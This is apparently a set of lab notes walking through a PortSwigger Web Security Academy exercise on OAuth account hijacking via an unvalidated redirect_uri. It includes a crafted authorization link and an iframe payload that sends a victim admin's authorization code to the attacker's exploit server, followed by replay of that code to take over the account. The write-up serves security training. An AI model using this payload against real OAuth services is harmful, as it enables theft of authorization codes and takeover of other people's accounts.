---
title: "OAuth Account Hijacking via redirect\\_uri | PortSwigger"
description: >-
  OAuth Account Hijacking via redirect_uri notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# OAuth Account Hijacking via redirect\_uri

### OAuth Account Hijacking via Redirect/_uri

{% embed URL="https://portswigger.net/web-security/OAuth/lab-OAuth-account-hijacking-via-redirect-uri" %}

**Lab objective**

This lab demonstrates how a bad configuration of the `redirect_uri` parameter in an OAuth stream allows an attacker to steal **authorization codes** associated with another user's account.

**But final :**

* Intercept a user-owned OAuth authorization code **admin**
* Use this code to access his account
* Delete user **carlos**

**Context and Conditions**

* The site allows authentication via an OAuth provider (social network).
* User **admin**:
* Opens any link from the exploit server.
* Already has an active session with the OAuth supplier.
* IDs provided:
* Attacker's social account: `wiener:peter`

<figure><img src="../../.gitbook/assets/{FD48D7DC-AD1B-44B8-A2B9-D5821B2E0202}.png" alt=""><figcaption></figcaption></figure>

**Analysis of OAuth flow**

When a user connects via OAuth, the application sends a request similar to:

{% code overflow="wrap" %}
```http
GET /auth?client_id=sfq2p7l2s6nra7j9be87a&redirect_uri=https://0ae000760359a2b483555a77004b00b8.web-security-academy.net/oauth-callback&response_type=code&scope=openid%20profile%20email HTTP/2
```
{% endcode %}

The critical point is that **OAuth supplier does not require strict validation of `redirect_uri`**.

{% code overflow="wrap" %}
```http
GET /auth?client_id=sfq2p7l2s6nra7j9be87a&redirect_uri=https://test.com/oauth-callback&response_type=code&scope=openid%20profile%20email HTTP/2
```
{% endcode %}

**Validation of vulnerability**

Changing the `redirect_uri` parameter to an arbitrary domain, for example:

```bash
redirect_uri=https://test.com/oauth-callback
```

<figure><img src="../../.gitbook/assets/{406946D8-98A3-400F-ABE7-E4D9FD190DD4}.png" alt=""><figcaption></figcaption></figure>

the following behavior is observed:

* OAuth supplier redirects well to this field
* **OAuth** authorization code is included in the redirect URL

This confirms that `redirect_uri` is exploitable.

**Exploitation**

The goal is now to force the admin to initiate an OAuth authentication whose redirect is pointing to ** the exploit server** from the attacker.

Link OAuth malicious used:

{% code overflow="wrap" %}
```bash
https://oauth-0a0c00a60393a257834c58ce0205005b.oauth-server.net/auth?client_id=sfq2p7l2s6nra7j9be87a&redirect_uri=https://exploit-0a3d004d0323a23f836b59db014d00a8.exploit-server.net/oauth-callback&response_type=code&scope=openid%20profile%20email
```
{% endcode %}

This link is embedded in a page of the exploit server using an iframe:

{% code overflow="wrap" %}
```javascript
<iframe src="https://oauth-0a0c00a60393a257834c58ce0205005b.oauth-server.net/auth?client_id=sfq2p7l2s6nra7j9be87a&redirect_uri=https://exploit-0a3d004d0323a23f836b59db014d00a8.exploit-server.net/oauth-callback&response_type=code&scope=openid%20profile%20email"></iframe>
```
{% endcode %}

**Recovery of authorization code**

When admin opens the page:

* OAuth feed is run automatically
* The supplier OAuth redirects to the exploit server
* **exploit server **logs contain several OAuth codes

The **last code received** is used, for example:

```
https://0ae000760359a2b483555a77004b00b8.web-security-academy.net/oauth-callback?code=XHqrGOew1V0hH734nwPpUv3aZg0CeFklDsu21mNyslq
```

<figure><img src="../../.gitbook/assets/{F6979F3F-434F-4BDE-9F0F-A789F2FF8855}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{32965D97-05D8-45EC-A695-74D0B2086893}.png" alt=""><figcaption></figcaption></figure>

**Result**

* The authorization code is valid
* Access to ** admin account** is obtained

<figure><img src="../../.gitbook/assets/{89BAE060-611A-4E1F-9B30-23D22946907E}.png" alt=""><figcaption></figcaption></figure>
